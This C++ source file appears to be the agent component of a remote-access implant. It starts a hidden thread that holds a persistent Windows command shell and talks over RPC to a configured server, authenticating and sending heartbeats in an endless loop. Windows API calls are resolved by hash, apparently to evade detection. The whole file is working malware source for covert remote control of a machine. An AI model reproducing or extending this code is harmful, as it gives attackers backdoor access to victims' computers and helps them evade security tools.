#include "pch.h"
#include "rpc_agent.h"

#include <Windows.h>

#include <stdlib.h>

#include "api_resolver.h"
#include "diag_log.h"
#include "persistent_cmd.h"
#include "rpc_client_config.h"
#include "rpc_session_client.h"
#include "transport_config.h"

#pragma comment(lib, "Rpcrt4.lib")

extern "C" void* __RPC_USER midl_user_allocate(size_t size) {
    return malloc(size);
}

extern "C" void __RPC_USER midl_user_free(void* ptr) {
    free(ptr);
}

namespace {

void RunRpcAgent(const RpcClientConfig& config) {
    PersistentCmd shell;
    if (!shell.Init()) {
        DEBUG_OUTPUT("[AGENT] Failed to initialize persistent shell.\n");
        return;
    }

    RpcSessionClient session(config, shell);
    if (!session.Open()) {
        DEBUG_OUTPUT("[AGENT] Failed to create RPC binding.\n");
        return;
    }

    bool authenticated = false;
    while (true) {
        if (!authenticated) {
            session.ResetCommandSession();
            authenticated = session.Authenticate();
        } else {
            const HeartbeatResult heartbeat = session.Heartbeat();
            if (heartbeat == HeartbeatResult::Reauthenticate) {
                authenticated = false;
            }
        }

        const auto sleep =
            rpc::api::Resolve<decltype(&Sleep)>(rpc::api::H_Sleep);
        if (sleep == nullptr) {
            return;
        }
        sleep(session.HeartbeatIntervalMs());
    }
}

DWORD WINAPI RpcAgentThreadProc(LPVOID lpParam) {
    RpcClientConfig* config = static_cast<RpcClientConfig*>(lpParam);
    if (config == nullptr) {
        return 0;
    }

    if (!rpc::api::Initialize()) {
        DEBUG_OUTPUT("[AGENT] Failed to initialize hash-resolved APIs.\n");
        free(config);
        return 0;
    }

    RunRpcAgent(*config);
    free(config);
    return 0;
}

}  // namespace

void StartRpcAgent() {
    RpcClientConfig* config = static_cast<RpcClientConfig*>(
        malloc(sizeof(RpcClientConfig)));
    if (config == nullptr) {
        return;
    }

    if (!LoadRpcClientConfig(*config)) {
        free(config);
        DEBUG_OUTPUT("[AGENT] Missing RPC client configuration.\n");
        return;
    }

    const auto createThread =
        rpc::api::Resolve<decltype(&CreateThread)>(rpc::api::H_CreateThread);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (createThread == nullptr || closeHandle == nullptr) {
        free(config);
        return;
    }

    HANDLE thread = createThread(
        nullptr,
        0,
        RpcAgentThreadProc,
        config,
        0,
        nullptr);
    if (thread != nullptr) {
        closeHandle(thread);
    } else {
        free(config);
    }
}
